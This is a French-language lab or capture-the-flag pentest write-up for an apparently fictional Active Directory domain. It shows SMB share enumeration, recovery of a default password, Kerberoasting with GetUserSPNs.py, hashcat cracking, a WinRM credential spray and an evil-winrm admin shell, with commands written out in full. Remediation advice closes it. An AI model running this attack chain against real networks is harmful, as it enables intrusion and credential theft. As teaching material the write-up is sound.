---
subtitle: Dangerous services
Type of vulnerabilities: Kerberoasting, T558.003
author: Menoret Titouan, Hamet Hugo
---
## Executive Summary

Un partage SMB accessible à tout utilisateur authentifié a exposé un mot de passe par défaut utilisé pour de nouveaux comptes. En parallèle, un compte de service vulnérable au Kerberoasting a été identifié et son ticket cassé hors-ligne, donnant un accès administrateur sur une machine du domaine.

## Investigation & Technical Analysis
---
### Technical Incident Overview

Tentative d'exploit Kerberoast : pour récupérer le ticket Kerberos, 🛠️ **GetUserSPNs.py**.

### Scope & Methodology

> **Prérequis :**  
> -> Utilisateur `pentester:Password123!`  
> -> Scope : `10.42.0.0/24` et `10.0.42.0/24`

Outils utilisés : `nxc`, `smbclient`, `GetUserSPNs.py`, `hashcat`, `nxc winrm`, `evil-winrm-py`.

### Attack Chain & Detailed Findings

Après s'être connecté au VPN du projet, on liste les services sur lesquels on peut se connecter en tant qu'utilisateur anonyme, puis avec les identifiants données :

```
nxc smb 10.42.0.0/24 --shares
nxc smb 10.42.0.0/24 --shares -u pentester -p 'Password123!'
```

Piste d'investigation et utilisé dans d'autres flags ulterieurs, ici en se connectant aux differents shares listés juste avant on a nottament :

```
SMB 10.42.0.42 445 DC01 HUB READ A public share for all HOUNDLABS's employees
```

On s'y connecte de cette manière :

```
smbclient //10.42.0.42/HUB -U pentester%'Password123!'
```

Ensuite on recupere le fichier `onboarding_memo.pdf` qui s'y trouve :

```
get onboarding_memo.pdf
```

Dans lequel on trouve un mot de passe pour les nouveaux comptes que l'on utilisera plus tard : `F3nR1rS3c!`

Génerer les hosts :

```
nxc smb 10.42.0.0/24 --shares -u pentester -p 'Password123!' --generate-hosts-file hosts.txt

cat hosts.txt >> /etc/hosts
```

Dans `/etc/hosts`, on trouve la ligne :

```
10.42.0.42    DC01.HOUNDLABS.EPI    HOUNDLABS.EPI    DC01
```

**[T1558.003 – Kerberoasting]**
https://attack.mitre.org/techniques/T1558/003/
Donc on essaie :

```
GetUserSPNs.py "$DOMAIN/$USER:$PASSWORD" -dc-ip $DC_IP -request -outputfile tickets_kerberoast.txt
```

Tentative de casser le hash : 🛠️ **hashcat**

```
hashcat -m 13100 tickets_kerberoast.txt /usr/share/wordlists/rockyou.txt
```

On récupère les identifiants : 🔑 `g.clooney:CoffeeMug!1`

Scan avec 🛠️ nxc winrm pour tenter une authentification sur les différents domaines du réseau :

```
nxc winrm "10.42.0.0/24" -u g.clooney -p 'CoffeeMug!1'
```

Pour chaque utilisateur, on scanne avec `nxc winrm` pour tenter une authentification sur les différents domaines du réseau :

```sh
nxc winrm "10.42.0.0/24" -u g.clooney -p 'CoffeeMug!1'
  > SIRIUS [+] HOUNDLABS.EPI\g.clooney:CoffeeMug!1 (admin)
```

🛠️ **evil-winrm pour accéder au shell du domaine où l'authentification a fonctionné
```
evil-winrm-py --ip 10.42.0.157 -u g.clooney -p 'CoffeeMug!1'
```

✅ Le flag se trouve sur le bureau de l'utilisateur
```
type /Users/g.clooney/Desktop/flag2.txt
```
### Root Cause Analysis

Partage SMB `HUB` accessible en lecture à tout utilisateur authentifié, contenant un mot de passe par défaut en clair, combiné à un compte de service (`g.clooney`) kerberoastable avec un mot de passe faible cassé via rockyou.txt.

### Indicators of Compromise

- Compte initial : `pentester`
- Compte compromis : `g.clooney` (compte de service kerberoastable)
- Partage SMB : `\\10.42.0.42\HUB`
- Fichier : `onboarding_memo.pdf` (contient le mot de passe `F3nR1rS3c!`)
- Domain Controller : `DC01.HOUNDLABS.EPI` (10.42.0.42)
- Hôte compromis : `10.42.0.157`
- Fichier : `tickets_kerberoast.txt`

## Impact Analysis

CVSS  estimé : critical (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H) = 9.9 — accès admin obtenu sur une machine du domaine à partir d'un compte faiblement privilégié, sans interaction utilisateur. Le mot de passe par défaut exposé (`F3nR1rS3c!`).

## Remediation & Recommendations

- Restreindre les permissions du partage `HUB`.
- Ne jamais stocker de mot de passe en clair dans un document partagé.
- Forcer l'installation de mots de passe forts.

## Appendices

Pour les logs, hashcat etc : voir blocs de commandes ci-dessus.

Pièce jointe liée : `onboarding_memo.pdf`
